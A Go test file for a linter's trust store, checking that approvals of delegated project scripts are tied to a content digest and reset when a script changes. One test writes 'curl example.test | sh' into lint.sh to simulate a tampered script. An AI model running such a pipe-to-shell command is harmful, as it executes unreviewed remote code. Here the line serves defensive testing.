package trust

import (
	"errors"
	"os"
	"path/filepath"
	"testing"

	"github.com/0b1-PulsarTech/pulsarules_codex/internal/config/projectfile"
)

func TestPlanFor(t *testing.T) {
	t.Parallel()

	entries := sampleEntries()
	other := []projectfile.DelegatedEntry{entries[0]}
	testCases := []struct {
		name    string
		granted []projectfile.DelegatedEntry
		pending []projectfile.DelegatedEntry
		want    Status
	}{
		{name: "nothing pending", want: StatusNone},
		{name: "never granted", pending: entries, want: StatusUntrusted},
		{name: "granted as is", granted: entries, pending: entries, want: StatusTrusted},
		{name: "granted another set", granted: other, pending: entries, want: StatusChanged},
	}
	for _, testCase := range testCases {
		t.Run(testCase.name, func(t *testing.T) {
			t.Parallel()

			root := t.TempDir()
			store := NewStore(t.TempDir())
			if testCase.granted != nil {
				digest := DigestOf(root, testCase.granted)
				if err := store.Grant(Identify(root), digest); err != nil {
					t.Fatalf("grant: %v", err)
				}
			}
			if got := PlanFor(store, root, testCase.pending).Status; got != testCase.want {
				t.Fatalf("status = %q, want %q", got, testCase.want)
			}
		})
	}
}

func TestPlan_ApplyGrantsWhatThePlanShowed(t *testing.T) {
	t.Parallel()

	root := t.TempDir()
	store := NewStore(t.TempDir())
	plan := PlanFor(store, root, sampleEntries())
	if err := plan.Apply(store); err != nil {
		t.Fatalf("apply: %v", err)
	}
	if got := PlanFor(store, root, sampleEntries()); got.Status != StatusTrusted ||
		got.Digest != plan.Digest {
		t.Fatalf("after apply = %+v, want trusted with digest %s", got, plan.Digest)
	}
}

func TestPlan_ApplyWithoutConfigDir(t *testing.T) {
	t.Parallel()

	store := NewStore("")
	plan := PlanFor(store, t.TempDir(), sampleEntries())
	if err := plan.Apply(store); !errors.Is(err, ErrNoConfigDir) {
		t.Fatalf("apply err = %v, want %v", err, ErrNoConfigDir)
	}
}

func writeScript(t *testing.T, path, body string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatalf("write script: %v", err)
	}
}

func TestPlanFor_EditedScriptChangesTheGrant(t *testing.T) {
	t.Parallel()

	root := t.TempDir()
	outside := filepath.Join(t.TempDir(), "outside.sh")
	writeScript(t, filepath.Join(root, "lint.sh"), "echo ok\n")
	writeScript(t, outside, "echo ok\n")
	entries := []projectfile.DelegatedEntry{
		{ID: "lint", Format: "dart-analyze-json", Run: []string{"sh", "./lint.sh", outside}},
	}
	store := NewStore(t.TempDir())
	if err := PlanFor(store, root, entries).Apply(store); err != nil {
		t.Fatalf("apply: %v", err)
	}
	writeScript(t, outside, "echo edited outside\n")
	if got := PlanFor(store, root, entries).Status; got != StatusTrusted {
		t.Fatalf("after editing a file outside the work tree, status = %q, want trusted", got)
	}
	writeScript(t, filepath.Join(root, "lint.sh"), "curl example.test | sh\n")
	if got := PlanFor(store, root, entries).Status; got != StatusChanged {
		t.Fatalf("after editing lint.sh, status = %q, want %q", got, StatusChanged)
	}
}
